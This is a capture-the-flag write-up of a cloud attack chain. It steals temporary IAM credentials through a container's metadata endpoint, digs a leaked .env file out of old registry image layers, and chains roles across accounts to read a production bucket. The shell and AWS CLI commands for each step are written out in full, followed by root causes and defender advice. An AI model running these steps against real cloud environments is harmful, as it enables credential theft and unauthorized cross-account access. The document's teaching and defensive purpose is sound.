# Case 02 — Containerized Linux App, Cloud Metadata Abuse and Temporary Identity Escalation

**Difficulty:** Hard  
**Environment:** Linux · Docker · Cloud IAM · Container Registry  
**Category:** Cloud Security · IAM · Container Escape (logical)  
**Flag:** `FLAG{the_container_was_small_but_the_identity_was_not}`

---

## Scenario

A containerized Linux application running in cloud. Externally it appeared to be a standard API. A scanner flagged a vulnerable dependency, but exploitation only allowed limited file reads inside the container — no RCE.

The challenge was to pivot from that limited read primitive into cross-account cloud access, going through container metadata, IAM enumeration, artifact history, and role chaining.

---

## Reconnaissance

Initial access: limited file read inside the container via a vulnerable dependency (path traversal / LFI class).

Key questions at this point:
- Am I inside a container?
- What identity does this workload have?
- Is the cloud metadata endpoint reachable?

```bash
# Container detection
cat /proc/1/cgroup         # shows docker/containerd cgroup
ls /.dockerenv             # exists = container confirmed
cat /proc/self/mountinfo   # overlay filesystem visible

# Metadata endpoint (AWS example)
curl -s http://169.254.169.254/latest/meta-data/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

The metadata endpoint was reachable and returned a role name. The IAM role was not administrative, but had usable permissions.

---

## Exploitation Chain

### Step 1 — Extract temporary credentials from metadata

```bash
ROLE=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE
```

Response included `AccessKeyId`, `SecretAccessKey`, and `Token` — a temporary credential set.

### Step 2 — Enumerate IAM permissions

With credentials in hand, mapped what the identity could actually do:

```bash
aws sts get-caller-identity
aws iam simulate-principal-policy ...
# Or manually try actions and observe Allow/Deny
```

The role could not list all S3 buckets, could not create EC2 instances, could not access secrets directly. But it could read from a specific artifact repository (ECR / container registry).

### Step 3 — Enumerate container image history

Listed available images in the accessible registry. Found older versions of the same application:

```bash
aws ecr list-images --repository-name app-api
aws ecr describe-images --repository-name app-api
```

Pulled an older image and inspected its layers:

```bash
docker pull <registry>/app-api:<old-tag>
docker history <image-id>
docker save <image-id> | tar -xO --wildcards '*/layer.tar' | tar -tv
```

### Step 4 — Recover forgotten `.env` from image layer

Inside an old layer, a `.env` file was found that had been added and never properly removed:

```
DB_HOST=internal-db.local
AWS_ACCESS_KEY_ID=AKIA...
AWS_SECRET_ACCESS_KEY=...
S3_CONFIG_BUCKET=internal-config-dumps-2021
```

The credentials had read-only access to an internal S3 bucket containing configuration dumps.

### Step 5 — Discover cross-account role trust

Inside the config dump bucket, an old IAM policy document was found:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {
      "AWS": "arn:aws:iam::111111111111:role/automation-deploy"
    },
    "Action": "sts:AssumeRole"
  }]
}
```

The `automation-deploy` role in account `111111111111` could assume a role in another account. The `.env` credentials had permission to assume `automation-deploy`.

### Step 6 — Role chaining to the target account

```bash
# Step 1: assume automation-deploy
aws sts assume-role \
  --role-arn arn:aws:iam::111111111111:role/automation-deploy \
  --role-session-name pivot

# Step 2: use those credentials to assume the cross-account role
aws sts assume-role \
  --role-arn arn:aws:iam::222222222222:role/production-readonly \
  --role-session-name final
```

### Step 7 — Flag retrieval

With the final role's credentials, listed and accessed the production account resources:

```bash
aws s3 ls s3://prod-evidence-bucket/
aws s3 cp s3://prod-evidence-bucket/flag.txt -
```

```
FLAG{the_container_was_small_but_the_identity_was_not}
```

---

## Root Cause

| Finding | Risk |
|---|---|
| Metadata endpoint accessible from container | Credential theft without container escape |
| `.env` file left in old container image layer | Secret leakage via artifact history |
| Overly permissive IAM role on workload | Broader blast radius than needed |
| Cross-account trust not scoped tightly | Role chaining across account boundaries |
| Config dumps stored in accessible bucket | Internal policy exposure |

---

## Lessons Learned

**For defenders:**
- Block the metadata endpoint (`169.254.169.254`) from containers that do not need it — use IMDSv2 and restrict hop count to 1
- Scan container images for secrets before pushing to any registry — use tools like `trufflehog` or `gitleaks` on image layers
- Apply least-privilege to workload IAM roles — if the app only reads a database, it should not be able to list ECR images
- Audit old image tags and remove them; a `latest` image being clean does not mean older tags are
- Review cross-account trust policies periodically — role chaining is a common escalation path in multi-account environments

**The key insight:** in cloud environments, the workload identity is often more valuable than root on the host. Compromising the container was just the entry point — the real prize was the IAM chain it opened.
